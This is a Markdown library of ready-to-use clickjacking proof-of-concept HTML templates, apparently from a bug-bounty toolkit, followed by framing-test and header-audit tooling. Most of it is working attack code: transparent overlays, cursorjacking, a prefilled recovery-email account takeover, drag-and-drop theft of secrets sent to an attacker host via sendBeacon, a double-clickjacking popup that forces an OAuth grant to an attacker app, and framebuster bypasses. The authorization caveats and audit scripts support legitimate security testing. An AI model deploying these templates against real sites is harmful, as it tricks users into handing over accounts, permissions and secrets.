# PoC HTML Library & Tooling

Copy-paste PoC templates for every variant, plus framing-test one-liners and an
XFO/`frame-ancestors` audit script. Replace `‹…›` placeholders; keep everything on your
own host and your own test accounts. Legend: `‹…›` placeholder · `▸` · `⚑` · `★`.

> ⚑ Tune `top/left` (or crop offsets) to the **actual** button pixel coordinates on the
> target — inspect the live page in your browser and adjust. Use a screen recording, not a
> screenshot, as your evidence (`05`).

---

## 1. Classic transparent-overlay (single click) ★
```html
<!DOCTYPE html><html><head><style>
  body{margin:0;font-family:sans-serif}
  #decoy{position:absolute;top:0;left:0;width:100%;height:100%;z-index:1;
         display:flex;align-items:center;justify-content:center;font-size:28px}
  #tgt{position:absolute;top:0;left:0;width:100%;height:100%;z-index:2;
       opacity:0.0001;border:0}
  /* move the lure so the "CLICK" text sits over the real button at (‹bx›,‹by›) */
  #hint{position:absolute;top:‹by›px;left:‹bx›px;z-index:0}
</style></head><body>
  <div id="decoy"><div id="hint">⬇ CLICK HERE TO WIN ⬇</div></div>
  <iframe id="tgt" src="https://‹target›/account/settings"></iframe>
</body></html>
```

## 2. Opaque decoy + `pointer-events` pass-through (inverse model)
Fully convincing visible decoy; clicks fall through to the invisible target beneath.
```html
<style>
  #tgt{position:absolute;top:0;left:0;width:100%;height:100%;z-index:1;opacity:0.01;border:0}
  #decoy{position:absolute;top:0;left:0;width:100%;height:100%;z-index:2;
         pointer-events:none;background:#fff}
  #btn{position:absolute;top:‹by›px;left:‹bx›px}  /* fake button over the real one */
</style>
<iframe id="tgt" src="https://‹target›/path"></iframe>
<div id="decoy"><button id="btn">Play</button></div>
```

## 3. Oversized-iframe crop (isolate one control) + scale
```html
<style>
  .win{position:absolute;top:120px;left:60px;width:140px;height:44px;overflow:hidden;
       outline:2px dashed #ccc}
  .win iframe{position:absolute;left:-‹bx›px;top:-‹by›px;width:1280px;height:4000px;
              border:0;opacity:0.0001;transform:scale(1)}
  .lure{position:absolute;top:120px;left:60px;width:140px;height:44px;
        display:flex;align-items:center;justify-content:center;z-index:-1}
</style>
<div class="win"><iframe src="https://‹target›/settings" scrolling="no"></iframe></div>
<div class="lure">Continue →</div>
```
⚑ `scrolling="no"` + a `#fragment` in `src` (e.g. `/settings#dangerZone`) scrolls the
control into the crop window (`02` A7).

## 4. Follow-the-cursor overlay
```html
<iframe id="f" src="https://‹target›/path" style="position:absolute;opacity:0.0001;
  width:300px;height:80px;border:0;z-index:2"></iframe>
<div style="position:absolute;z-index:1">Move your mouse and click!</div>
<script>
  var f=document.getElementById('f');            // ‹bx›,‹by› = button offset inside the frame
  onmousemove=function(e){f.style.left=(e.clientX-‹bx›)+'px';f.style.top=(e.clientY-‹by›)+'px';};
</script>
```

## 5. Cursorjacking (fake cursor offset)
```html
<style>html{cursor:none} #fake{position:fixed;pointer-events:none;z-index:9;width:20px}</style>
<img id="fake" src="cursor.png">
<iframe id="f" src="https://‹target›/path" style="position:absolute;opacity:0.0001;border:0;
  width:100%;height:100%;z-index:2"></iframe>
<script>
  var dx=120,dy=90,fk=document.getElementById('fake');   // fake cursor drawn offset by (dx,dy)
  onmousemove=function(e){fk.style.left=(e.clientX+dx)+'px';fk.style.top=(e.clientY+dy)+'px';};
</script>
```

## 6. Filljacking (prefilled-form via GET) ★
```html
<style>
  #f{position:absolute;top:0;left:0;width:100%;height:100%;opacity:0.0001;border:0;z-index:2}
  #d{position:absolute;top:‹by›px;left:‹bx›px;z-index:1}
</style>
<iframe id="f" src="https://‹target›/account/profile?recovery_email=attacker@evil.test"></iframe>
<div id="d"><button>Claim reward</button></div>  <!-- sits over the real Save button -->
```

## 7. Drag-and-drop exfiltration ★
Victim drags the selected secret out of the framed page into the drop zone.
```html
<iframe id="f" src="https://‹target›/page-with-secret" style="position:absolute;
  opacity:0.0001;width:500px;height:300px;border:0;z-index:2"></iframe>
<div id="lure" style="position:absolute;top:0;left:0">🍎 Drag the apple into the basket 🧺</div>
<div id="basket" ondragover="event.preventDefault()"
     ondrop="navigator.sendBeacon('https://‹YOUR-HOST›/x',event.dataTransfer.getData('text'))"
     style="position:absolute;top:350px;left:200px;width:120px;height:120px;border:2px solid">
</div>
```
⚑ The HTML5 DnD API allows the **user-initiated** drag to cross origins; you receive the
value in `drop`.

## 8. Double-clickjacking skeleton ★★ (no iframe — defeats XFO + `frame-ancestors` + SameSite)
```html
<!-- attacker page: opened as a popup on the victim's first gesture -->
<!DOCTYPE html><html><body>
<h2>Verify you are human — double-click the button</h2>
<button id="go">Double-click to continue</button>
<script>
  // 1) first mousedown: swap the OPENER (original tab) to the sensitive page
  document.getElementById('go').addEventListener('mousedown',function(){
     if(window.opener){ window.opener.location = 'https://‹target›/oauth/authorize?client_id=‹ATTACKER_APP›&…'; }
     // 2) close this popup so the SECOND click lands on the swapped opener's "Allow" button
     setTimeout(function(){ window.close(); }, 0);
  });
</script>
</body></html>

<!-- launcher (must open the popup from a user gesture so it is not blocked) -->
<button onclick="window.open('/popup.html','_blank','width=400,height=300')">Play</button>
```
⚑ The opener navigation is **top-level same-site**, so the victim's cookies (even
`SameSite=Lax/Strict`) are sent; no frame means XFO/`frame-ancestors` never apply (`04`
§E10). Align the target page so its "Allow/Confirm" button is where the second click lands.

## 9. Framebuster bypass — HTML5 sandbox ★
```html
<!-- sandbox WITHOUT allow-top-navigation: top.location busters cannot fire -->
<iframe sandbox="allow-forms" src="https://‹target›/path"           <!-- forms work, scripts (buster) off -->
        style="position:absolute;opacity:0.0001;width:100%;height:100%;border:0;z-index:2"></iframe>
<!-- if the page needs its own JS: sandbox="allow-forms allow-scripts" (still no top nav) -->
```

## 10. Framebuster bypass — `onbeforeunload` / 204 flush
```html
<script>
  // F3: prompt the victim to "stay" when the buster tries to navigate
  window.onbeforeunload=function(){return "Are you sure you want to leave?";};
  // F2: on each bust attempt, redirect top to a 204 endpoint to cancel navigation silently
  var n=0; function flush(){ top.location='https://‹YOUR-HOST›/204'; }  // /204 returns HTTP 204
</script>
<iframe src="https://‹target›/path" style="opacity:0.0001;width:100%;height:100%;border:0"></iframe>
```

## 11. Double framing (F4)
```html
<!-- outer attacker page frames an intermediate page that itself frames the target -->
<iframe src="https://‹YOUR-HOST›/inner.html" style="width:100%;height:100%;border:0"></iframe>
<!-- inner.html: -->
<iframe src="https://‹target›/path" style="opacity:0.0001;width:100%;height:100%;border:0"></iframe>
```

## 12. Mobile tapjacking note (Android, authorized app test)
Web analogue is a transparent mobile-browser overlay (template 1). For native, a PoC app
draws a `TYPE_APPLICATION_OVERLAY` window over the target control. Defender fix to cite:
`android:filterTouchesWhenObscured="true"` and `FLAG_SECURE`. Keep native PoCs to your own
device / authorized app.

---

## Tooling

### Burp Clickbandit ★
Burp's built-in clickjacking PoC generator. Burp menu → **Clickbandit** → copy the JS into
the target tab's console (or run via Burp's browser) → **record** the clicks you want the
victim to make → Burp emits a ready **overlay PoC HTML** with the decoy and transparent
iframe aligned to the recorded actions. Fastest way to a working single-/multi-click PoC;
hand-tune offsets afterward. (Clickbandit works against frameable targets; for
header-defended targets use the §E bypasses or double-clickjacking.)

### Framing-test one-liners
Fastest "is it frameable?" check — drop in a local HTML file and open in a browser:
```html
<iframe src="https://‹target›/path" style="width:800px;height:600px"></iframe>
```
- Renders the authenticated page → **frameable** (candidate).
- Blank / "refused to connect" / console `X-Frame-Options`/CSP error → header-protected
  (try §E/§F or double-clickjacking).
- Renders a **login** page → session/`SameSite` blocking (same-site frame, non-cookie
  action, or double-clickjacking — `01` §4).

### Header audit — curl
```bash
curl -sSD - -o /dev/null "https://‹target›/path" \
  | grep -iE 'x-frame-options|content-security-policy'
# look for: absent header (E1), ALLOW-FROM (E2), multiple/joined values (E3),
#           frame-ancestors typo/broad (E5/E6), or header only on some paths (E4).
```

### Header audit — many URLs (scope sweep)
```bash
# feed a list of in-scope sensitive URLs on stdin; flags ones missing BOTH protections
while read u; do
  h=$(curl -sSkD - -o /dev/null "$u")
  echo "$h" | grep -qiE 'x-frame-options|frame-ancestors' \
    || echo "FRAMEABLE?: $u"
done < urls.txt
# Then open each FRAMEABLE? hit in a real browser — a header check alone is not proof
# (JS framebuster or meta tag may still apply, and presence ≠ correct config).
```

### Scanners / helpers
- **Nuclei** — templates flag missing/weak `X-Frame-Options` / `frame-ancestors`
  (`http/misconfiguration/*clickjacking*`, header-security templates). Triage each hit —
  a missing header is only a lead until you confirm a sensitive frameable action.
- **`clickjacking` / framing test extensions**, OWASP ZAP passive rules — same caveat.
- **Browser devtools** — Console shows the exact "Refused to frame" reason (XFO vs CSP) and
  the Network tab shows the response headers; use it to classify defense (§E) quickly.

### Payload / reference sources
- PortSwigger clickjacking labs (practice the overlay, prefilled-form, framebuster-sandbox,
  and multistep labs).
- PayloadsAllTheThings / HackTricks clickjacking pages (overlay + framebuster snippets).
- OWASP Clickjacking Defense Cheat Sheet (to write the remediation section).

> ⚑ A missing header or a scanner hit is a **lead**, not a finding. Confirm (1) a sensitive
> state-changing action, (2) that it is frameable/swap-able in a real browser, and (3) that
> it fires authenticated on your own test account — before you report. Keep all activity in
> scope and respect program rules.

---

## References
- [PortSwigger — Clickjacking (UI redressing) + labs](https://portswigger.net/web-security/clickjacking)
- [PortSwigger — Clickbandit](https://portswigger.net/burp/documentation/desktop/tools/clickbandit)
- [OWASP — Clickjacking Defense Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Clickjacking_Defense_Cheat_Sheet.html)
- [The Hacker News — DoubleClickjacking (Paulos Yibelo)](https://thehackernews.com/2025/01/new-doubleclickjacking-exploit-bypasses.html)
